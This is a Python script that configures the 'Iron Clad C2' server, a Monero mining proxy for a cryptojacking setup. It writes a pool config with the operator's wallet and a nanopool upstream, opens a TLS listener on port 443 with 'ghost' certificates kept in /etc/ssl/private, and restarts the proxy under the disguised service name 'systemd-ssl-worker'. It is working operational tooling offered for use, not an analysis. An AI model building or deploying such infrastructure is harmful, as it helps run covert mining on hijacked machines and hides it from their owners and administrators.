#!/usr/bin/env python3
import json
import argparse
import sys
import os

# [Location: C2 Server, Date: $(date)]
# Config Generator for Iron Clad C2

CONFIG_PATH = "/etc/ssl/private/proxy_config.json"
CERT_PATH = "/etc/ssl/private/ghost.crt"
KEY_PATH = "/etc/ssl/private/ghost.key"

def main():
    parser = argparse.ArgumentParser(description="Update Iron Clad C2 Configuration")
    parser.add_argument("--wallet", required=True, help="Your Monero Wallet Address")
    parser.add_argument("--pool", default="xmr-eu1.nanopool.org:14444", help="Upstream Pool Address (Default: nanopool)")
    parser.add_argument("--port", type=int, default=443, help="C2 Listening Port (Default: 443)")

    args = parser.parse_args()

    if not os.path.exists(CONFIG_PATH):
        print(f"[!] Error: {CONFIG_PATH} not found. Run setup_c2.sh first.")
        # Create a new structure if not found (fallback)
        config = {
            "background": False,
            "log-file": None,
            "access-log-file": None,
            "retries": 5,
            "retry-pause": 5,
            "donate-level": 0,
            "coin": "XMR",
            "custom-diff": 0,
            "syslog": False,
            "verbose": False,
            "workers": True,
            "http": { "enabled": False },
            "bind": [
                {
                    "host": "0.0.0.0",
                    "port": args.port,
                    "tls": True,
                    "tls-cert": CERT_PATH,
                    "tls-key": KEY_PATH
                }
            ],
            "pools": [
                {
                    "algo": "rx/0",
                    "coin": "monero",
                    "url": args.pool,
                    "user": args.wallet,
                    "pass": "x",
                    "rig-id": "C2_Master",
                    "keepalive": True,
                    "enabled": True,
                    "tls": True
                }
            ]
        }
    else:
        # Load existing (template)
        try:
            with open(CONFIG_PATH, "r") as f:
                config = json.load(f)

            # Update values
            config["pools"][0]["user"] = args.wallet
            config["pools"][0]["url"] = args.pool
            config["bind"][0]["port"] = args.port

        except Exception as e:
            print(f"[!] Error reading config: {e}")
            sys.exit(1)

    # Save back
    try:
        with open(CONFIG_PATH, "w") as f:
            json.dump(config, f, indent=4)
        print(f"[*] Configuration updated at {CONFIG_PATH}")
        print(f"[*] Wallet: {args.wallet}")
        print(f"[*] Pool: {args.pool}")
        print("[*] Restarting service...")
        os.system("systemctl restart systemd-ssl-worker")
        print("[+] Service restarted. Check status with: systemctl status systemd-ssl-worker")

    except PermissionError:
        print("[!] Error: Permission denied. Run with sudo.")
        sys.exit(1)

if __name__ == "__main__":
    main()
